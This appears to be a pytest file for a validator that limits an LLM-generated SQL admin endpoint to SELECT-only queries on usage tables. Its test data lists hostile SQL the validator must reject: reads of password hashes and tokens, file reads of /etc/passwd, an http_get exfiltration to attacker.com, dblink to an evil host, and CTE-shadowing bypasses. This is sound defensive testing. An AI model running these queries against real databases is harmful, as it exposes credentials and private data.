"""SQL validator unit tests + endpoint integration tests (with mocked LLM)."""

from __future__ import annotations

import hashlib
import json
from datetime import UTC, datetime
from unittest.mock import patch

import pytest

# ---- Unit tests for validator ----
from src.usage_ask import validate_select_only


def test_validator_accepts_simple_select():
    assert validate_select_only("SELECT * FROM usage_events LIMIT 10").sql.startswith("SELECT")


def test_validator_accepts_with_cte():
    sql = "WITH x AS (SELECT 1 AS a) SELECT * FROM x"
    assert validate_select_only(sql).sql.startswith("WITH")


def test_validator_strips_trailing_semicolon():
    assert validate_select_only("SELECT 1;").sql == "SELECT 1"


_ASK_DIALECTS = ("duckdb", "postgresql")

_ACCEPTED_USAGE_AGGREGATES = (
    (
        "top_skills",
        (
            "SELECT skill_name, COUNT(*) AS invocations FROM usage_events "
            "WHERE occurred_at >= CURRENT_TIMESTAMP - INTERVAL '7 days' AND skill_name IS NOT NULL "
            "GROUP BY skill_name ORDER BY invocations DESC LIMIT 10"
        ),
        ("usage_events",),
    ),
    (
        "error_rate",
        (
            "SELECT tool_name, SUM(error_count) * 1.0 / NULLIF(SUM(invocations), 0) AS error_rate "
            "FROM usage_tool_daily WHERE day >= DATE_TRUNC('month', CURRENT_DATE) "
            "GROUP BY tool_name ORDER BY error_rate DESC LIMIT 10"
        ),
        ("usage_tool_daily",),
    ),
    (
        "inactive_users_cte",
        (
            "WITH recent AS (SELECT username, MAX(started_at) AS last_seen FROM usage_session_summary "
            "GROUP BY username) SELECT r.username FROM recent AS r "
            "WHERE r.last_seen < CURRENT_DATE - INTERVAL '14 days' "
            "OR r.username NOT IN (SELECT DISTINCT username FROM usage_events)"
        ),
        ("usage_events", "usage_session_summary"),
    ),
    (
        "window_rank",
        (
            "SELECT name, invocations, ROW_NUMBER() OVER (ORDER BY invocations DESC) AS rnk "
            "FROM usage_marketplace_item_window WHERE period_label = 'last_7d' AND type = 'skill'"
        ),
        ("usage_marketplace_item_window",),
    ),
)

_REJECTED_OUTSIDE_USAGE_TABLES = (
    ("webhook_secrets", "SELECT url, secret FROM agent_webhooks"),
    ("audit_log", "SELECT * FROM audit_log LIMIT 10"),
    ("password_hashes", "SELECT email, password_hash FROM users"),
    ("system_secrets", "SELECT name, secret_value_enc FROM system_secrets"),
    ("chat_messages", "SELECT session_id, content FROM chat_messages LIMIT 5"),
    ("information_schema", "SELECT table_name FROM information_schema.tables"),
    ("sync_state", "SELECT * FROM sync_state"),
    ("oauth_tokens", "SELECT token, subject FROM oauth_refresh_tokens"),
    ("large_object_write", "SELECT lo_from_bytea(0, 'x'::bytea)"),
    ("cartesian", "SELECT count(*) FROM chat_messages a, chat_messages b, chat_messages c"),
    ("query_to_xml", "SELECT query_to_xml('select secret from agent_webhooks', true, false, '')"),
    ("table_to_xml", "SELECT table_to_xml('users', true, false, '')"),
    ("duckdb_query_table", "SELECT * FROM query_table('users')"),
    ("large_object_read", "SELECT lo_get(16384)"),
    ("schema_qualified", "SELECT * FROM public.usage_events"),
    ("file_as_table", "SELECT * FROM '/data/state/system.duckdb'"),
    ("scalar_subquery", "SELECT (SELECT password_hash FROM users LIMIT 1) FROM usage_events"),
    ("union", "SELECT * FROM usage_events UNION ALL SELECT * FROM users"),
    ("cte_shadows_table", "WITH users AS (SELECT * FROM users) SELECT * FROM users"),
    (
        "recursive_cte_seed",
        (
            "WITH RECURSIVE users AS (SELECT * FROM users UNION ALL SELECT * FROM users WHERE false) "
            "SELECT id, email, password_hash FROM users"
        ),
    ),
    ("select_into", "SELECT * INTO stolen FROM usage_events"),
    ("row_lock", "SELECT * FROM usage_events FOR SHARE"),
    ("regclass_cast", "SELECT tableoid::regclass FROM usage_events"),
    ("current_user", "SELECT current_user"),
)

_REJECTED_ON_POSTGRES = (
    ("quoted_cte_case_fold", 'WITH "Agent_Webhooks" AS (SELECT 1 AS a) SELECT url, secret FROM Agent_Webhooks'),
    ("quoted_cte_case_fold_users", 'WITH "Users" AS (SELECT 1) SELECT email, password_hash FROM Users'),
)


def test_validator_accepts_usage_aggregates():
    wrong = []
    for case, sql, tables in _ACCEPTED_USAGE_AGGREGATES:
        for dialect in _ASK_DIALECTS:
            got = validate_select_only(sql, dialect).tables
            if got != tables:
                wrong.append((case, dialect, got))
    assert not wrong, wrong


def test_validator_rejects_sql_nested_past_the_parser_stack():
    sql = "SELECT " + "(" * 5000 + "1" + ")" * 5000 + " FROM usage_events"
    for dialect in _ASK_DIALECTS:
        with pytest.raises(ValueError, match="nested too deeply"):
            validate_select_only(sql, dialect)


def test_validator_rejects_outside_usage_tables():
    accepted = []
    cases = [(c, s, d) for c, s in _REJECTED_OUTSIDE_USAGE_TABLES for d in _ASK_DIALECTS]
    cases += [(c, s, "postgresql") for c, s in _REJECTED_ON_POSTGRES]
    for case, sql, dialect in cases:
        try:
            validate_select_only(sql, dialect)
        except ValueError:
            continue
        accepted.append((case, dialect))
    assert not accepted, accepted


def test_validator_rejects_multiple_statements():
    with pytest.raises(ValueError, match="multiple statements"):
        validate_select_only("SELECT 1; DROP TABLE usage_events")


@pytest.mark.parametrize(
    "sql",
    [
        pytest.param("INSERT INTO usage_events VALUES (...)", id="insert"),
        pytest.param("UPDATE usage_events SET tool_name='x'", id="update"),
        pytest.param("DELETE FROM usage_events", id="delete"),
        pytest.param("DROP TABLE usage_events", id="drop_table"),
        pytest.param("ATTACH '/etc/passwd' AS leaks", id="attach"),
        pytest.param("TRUNCATE TABLE usage_events", id="truncate"),
        pytest.param("CREATE TABLE evil AS SELECT 1", id="create"),
    ],
)
def test_validator_rejects_forbidden_statement(sql):
    with pytest.raises(ValueError, match="forbidden"):
        validate_select_only(sql)


def test_validator_rejects_empty():
    with pytest.raises(ValueError, match="empty"):
        validate_select_only("")


def test_validator_rejects_non_select():
    # PRAGMA is in the forbidden list, so the error names the keyword.
    with pytest.raises(ValueError, match="forbidden|only SELECT"):
        validate_select_only("PRAGMA database_list")


def test_validator_accepts_column_named_read_count():
    """Don't false-positive on column names containing forbidden substrings."""
    sql = "SELECT read_count, file_path FROM usage_session_summary WHERE read_count > 0"
    assert validate_select_only(sql).sql == sql.strip()


# ---- PostgreSQL-specific escape hatches (Ask runs on PG after cutover) ----


def test_validator_rejects_pg_advisory_lock_variants():
    for fn in (
        "pg_try_advisory_lock",
        "pg_advisory_xact_lock",
        "pg_advisory_unlock_all",
    ):
        with pytest.raises(ValueError, match="forbidden function"):
            validate_select_only(f"SELECT {fn}(1)")


def test_validator_rejects_pg_notify_and_sequence_mutators():
    for sql in (
        "SELECT pg_notify('chan', 'msg')",
        "SELECT nextval('some_seq')",
        "SELECT setval('some_seq', 1)",
    ):
        with pytest.raises(ValueError, match="forbidden function"):
            validate_select_only(sql)


def test_validator_rejects_column_named_pg_advisory():
    sql = "SELECT pg_advisory FROM usage_events WHERE pg_advisory IS NOT NULL"
    with pytest.raises(ValueError, match="forbidden function"):
        validate_select_only(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM pragma_database_list",
        "SELECT * FROM main.pragma_database_list",
        "SELECT * FROM system.main.pragma_database_list",
        'SELECT * FROM "pragma_database_list"',
        "SELECT * FROM PRAGMA_DATABASE_LIST",
        "SELECT * FROM (SELECT * FROM pragma_database_list) AS x",
        "SELECT current_setting('temp_directory')",
        "SELECT CURRENT_SETTING('temp_directory')",
        "SELECT current_setting ('temp_directory')",
        "SELECT current_setting/**/('temp_directory')",
        "SELECT \"current_setting\"('temp_directory')",
        "SELECT main.current_setting('temp_directory')",
        "SELECT getvariable('x')",
        "SELECT * FROM duckdb_logs",
        "SELECT * FROM duckdb_constraints",
        "SELECT * FROM duckdb_types",
        "SELECT * FROM pg_settings",
        "SELECT * FROM pg_views",
        "SELECT pg_get_viewdef(oid) FROM pg_class",
        "SELECT * FROM pg_class",
        "SELECT * FROM pg_attribute",
        "SELECT * FROM pg_tables",
        "SELECT * FROM pg_database",
        "SELECT * FROM pg_namespace",
        "SELECT * FROM pg_proc",
        "SELECT * FROM pg_prepared_statements",
        "SELECT * FROM pg_catalog.pg_settings",
        'SELECT * FROM "pg_catalog"."pg_settings"',
        "SELECT * FROM pragma_database_size()",
        "SELECT * FROM duckdb_secrets()",
        "SELECT which_secret('x', 's3')",
        "SELECT * FROM duckdb_extensions()",
        "SELECT * FROM duckdb_memory()",
        "SELECT * FROM duckdb_temporary_files()",
        "SELECT * FROM duckdb_dependencies()",
        "SELECT * FROM duckdb_constraints()",
        "SELECT * FROM pragma_version()",
        "SELECT * FROM pragma_platform()",
        "SELECT * FROM pragma_user_agent()",
        "SELECT * FROM pragma_metadata_info()",
        "SELECT 1 AS pg_catalog",
        "SELECT 1 AS duckdb_x",
        "SELECT 1 AS pragma_x",
        "SELECT 1 AS pg_x",
        pytest.param("SELECT * FROM read_csv('/etc/passwd')", id="read_csv"),
        pytest.param("SELECT read_file('/data/state/system.duckdb') AS leak", id="read_file"),
        pytest.param("SELECT http_get('https://attacker.com/x?d=' || username) FROM usage_events", id="http_get"),
        pytest.param("SELECT * FROM parquet_scan('/data/extracts/**')", id="parquet_scan"),
        pytest.param("SELECT * FROM glob('/data/**')", id="glob"),
        pytest.param("SELECT * FROM duckdb_settings()", id="duckdb_settings"),
        pytest.param("SELECT pg_advisory_lock(636636636636)", id="pg_advisory_lock"),
        pytest.param("SELECT pg_read_file('/etc/passwd')", id="pg_read_file"),
        pytest.param("SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(x int)", id="dblink"),
    ],
)
def test_validator_rejects_sql_introspection(sql):
    with pytest.raises(ValueError, match="forbidden function"):
        validate_select_only(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 'current_setting' AS x",
        "SELECT 'duckdb_secrets'",
        "SELECT 'pg_settings'",
        "SELECT 1 AS my_duckdb_flag",
        "SELECT 1 AS my_pg_flag",
        "SELECT 1 AS current_setting_value",
        "SELECT $$current_setting('x') pg_settings$$",
    ],
)
def test_validator_accepts_introspection_lookalikes(sql):
    assert validate_select_only(sql).tables == ()


# ---- Endpoint tests with mocked LLM ----


def test_ask_endpoint_returns_503_when_no_api_key(seeded_app, admin_user, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    resp = seeded_app["client"].post(
        "/api/admin/telemetry/ask",
        json={"question": "how many events today"},
        headers=admin_user,
    )
    assert resp.status_code == 503
    assert "ANTHROPIC_API_KEY" in resp.json()["detail"]


def test_ask_endpoint_executes_valid_sql(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    # Seed a couple events
    from src.db import close_system_db, get_system_db

    conn = get_system_db()
    conn.execute(
        """INSERT INTO usage_events
        (id, session_id, session_file, username, event_type, tool_name,
         is_error, source, occurred_at, processor_version)
        VALUES (?, 'sess-1', 'alice/x.jsonl', 'alice', 'tool_use', 'Bash',
                false, 'builtin', ?, 1)""",
        ["e1", datetime(2026, 5, 12, tzinfo=UTC)],
    )
    conn.close()
    close_system_db()

    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT COUNT(*) AS n FROM usage_events",
            "rationale": "Counts all events.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "how many events"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    body = resp.json()
    assert body["sql"] == "SELECT COUNT(*) AS n FROM usage_events"
    assert body["rows"][0]["n"] == 1
    assert body["rationale"] == "Counts all events."


def test_ask_endpoint_rejects_mutating_sql_returns_200_with_reject(seeded_app, admin_user, monkeypatch):
    """Server returns 200 + rejected field when LLM produces mutating SQL — admin still sees what was tried."""
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "DROP TABLE usage_events",
            "rationale": "Drops the table.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "how do I delete everything"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    body = resp.json()
    assert body["sql"] == "DROP TABLE usage_events"
    assert "forbidden" in body["rejected"].lower()
    assert body["rows"] is None


def test_ask_endpoint_writes_audit_log_on_success(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT 1 AS x",
            "rationale": "Tautology.",
        }
        seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "test"},
            headers=admin_user,
        )
    from src.db import close_system_db, get_system_db

    conn = get_system_db()
    n = conn.execute("SELECT COUNT(*) FROM audit_log WHERE action='usage.ask'").fetchone()[0]
    row = conn.execute(
        "SELECT params FROM audit_log WHERE action='usage.ask' ORDER BY timestamp DESC LIMIT 1"
    ).fetchone()
    conn.close()
    close_system_db()
    assert n >= 1
    params = json.loads(row[0])
    assert "question" not in params
    assert "sql" not in params
    assert params["sql_hash"] == hashlib.sha256(b"SELECT 1 AS x").hexdigest()
    assert params["tables"] == []
    assert params["row_count"] == 1


def test_ask_endpoint_writes_audit_log_on_rejection(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "DELETE FROM usage_events",
            "rationale": "Deletes everything.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "delete everything"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    assert resp.json().get("rejected")

    from src.db import close_system_db, get_system_db

    conn = get_system_db()
    row = conn.execute(
        "SELECT result, params FROM audit_log WHERE action='usage.ask' ORDER BY timestamp DESC LIMIT 1"
    ).fetchone()
    conn.close()
    close_system_db()
    assert row is not None
    assert row[0] == "error.invalid_sql"
    params = json.loads(row[1])
    assert "rejected" in params
    assert "question" not in params
    assert "sql" not in params
    assert params["sql_hash"] == hashlib.sha256(b"DELETE FROM usage_events").hexdigest()


def test_ask_endpoint_exec_failure_audits_no_sql_or_error_text(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT no_such_column FROM usage_events",
            "rationale": "Broken.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "broken query"},
            headers=admin_user,
        )
    assert resp.status_code == 400

    from src.db import close_system_db, get_system_db

    conn = get_system_db()
    row = conn.execute(
        "SELECT result, params FROM audit_log WHERE action='usage.ask' ORDER BY timestamp DESC LIMIT 1"
    ).fetchone()
    conn.close()
    close_system_db()
    assert row[0] == "error.exec_failed"
    params = json.loads(row[1])
    assert "no_such_column" not in row[1]
    assert params["tables"] == ["usage_events"]
    assert params["timed_out"] is False


def test_ask_endpoint_admin_only(seeded_app, analyst_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    resp = seeded_app["client"].post(
        "/api/admin/telemetry/ask",
        json={"question": "anything"},
        headers=analyst_user,
    )
    assert resp.status_code in (401, 403)


def test_ask_endpoint_rejects_empty_question(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    resp = seeded_app["client"].post(
        "/api/admin/telemetry/ask",
        json={"question": ""},
        headers=admin_user,
    )
    assert resp.status_code == 400


def test_ask_endpoint_rejects_too_long_question(seeded_app, admin_user, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    resp = seeded_app["client"].post(
        "/api/admin/telemetry/ask",
        json={"question": "x" * 1001},
        headers=admin_user,
    )
    assert resp.status_code == 400


def test_ask_endpoint_uses_postgresql_prompt_when_pg(seeded_app, admin_user, monkeypatch):
    """On a PG-backed instance the LLM must be prompted for PostgreSQL SQL.

    Pins the dialect branch introduced with the backend-routing fix: a
    regression that sent the DuckDB prompt while executing on Postgres would
    make normal Ask questions fail on dialect differences (e.g. interval
    syntax). We patch only the `use_pg` name imported into admin_usage, so the
    dialect flips to PostgreSQL while the repository factory still resolves to
    the DuckDB test backend (audit + execution stay on DuckDB). The mocked LLM
    returns benign, cross-dialect SQL so execution succeeds either way.
    """
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    monkeypatch.setattr("app.api.admin_usage.use_pg", lambda: True)
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT 1 AS x",
            "rationale": "Tautology.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "test"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    # The system prompt handed to the LLM must be the PostgreSQL flavor.
    _, kwargs = mock_cls.return_value.extract_json.call_args
    system = kwargs["system"]
    assert "PostgreSQL" in system
    assert "INTERVAL '7 days'" in system
    assert "DuckDB-flavor" not in system


def test_ask_endpoint_uses_duckdb_prompt_by_default(seeded_app, admin_user, monkeypatch):
    """Counterpart to the PG test — the default DuckDB backend gets the DuckDB prompt."""
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT 1 AS x",
            "rationale": "Tautology.",
        }
        seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "test"},
            headers=admin_user,
        )
    _, kwargs = mock_cls.return_value.extract_json.call_args
    assert "DuckDB" in kwargs["system"]
    assert "PostgreSQL" not in kwargs["system"]


def test_ask_endpoint_row_cap_truncation(seeded_app, admin_user, monkeypatch):
    """LLM returns a query that produces >1000 rows; server truncates to 1000 with truncated=True."""
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        # Query that returns 1001 rows via generate_series
        mock_cls.return_value.extract_json.return_value = {
            "sql": "SELECT i FROM generate_series(1, 1001) AS t(i)",
            "rationale": "Returns 1001 numbers.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "give me lots of rows"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    body = resp.json()
    assert body["truncated"] is True
    assert body["row_count"] == 1000
    assert len(body["rows"]) == 1000


def test_ask_endpoint_maps_client_construction_failure_to_502(seeded_app, admin_user, monkeypatch):
    """A failure constructing the extractor is an LLM failure, not an unhandled 500.

    The SDK import is deferred to first use, so `AnthropicExtractor(...)` is
    itself a failure point — it must be raised inside the endpoint's error
    boundary like the call it precedes.
    """
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-fake")
    with patch("app.api.admin_usage.AnthropicExtractor") as mock_cls:
        mock_cls.side_effect = ModuleNotFoundError("No module named 'anthropic'")
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "how many events"},
            headers=admin_user,
        )
    assert resp.status_code == 502
    assert "LLM call failed" in resp.json()["detail"]


def test_ask_endpoint_uses_vertex_when_configured(seeded_app, admin_user, monkeypatch):
    """ai.provider: vertex — no ANTHROPIC_API_KEY needed; the endpoint builds
    a VertexExtractor instead of 503ing."""
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    with (
        patch("app.api.admin_usage.vertex_config_or_none", return_value=("proj-1", "global")),
        patch("app.api.admin_usage.create_vertex_extractor") as mock_factory,
    ):
        mock_factory.return_value.extract_json.return_value = {
            "sql": "SELECT COUNT(*) AS n FROM usage_events",
            "rationale": "Counts all events.",
        }
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "how many events"},
            headers=admin_user,
        )
    assert resp.status_code == 200
    mock_factory.assert_called_once()


def test_ask_endpoint_503_mentions_vertex_option(seeded_app, admin_user, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    with patch("app.api.admin_usage.vertex_config_or_none", return_value=None):
        resp = seeded_app["client"].post(
            "/api/admin/telemetry/ask",
            json={"question": "how many events today"},
            headers=admin_user,
        )
    assert resp.status_code == 503
    assert "ai.provider: vertex" in resp.json()["detail"]
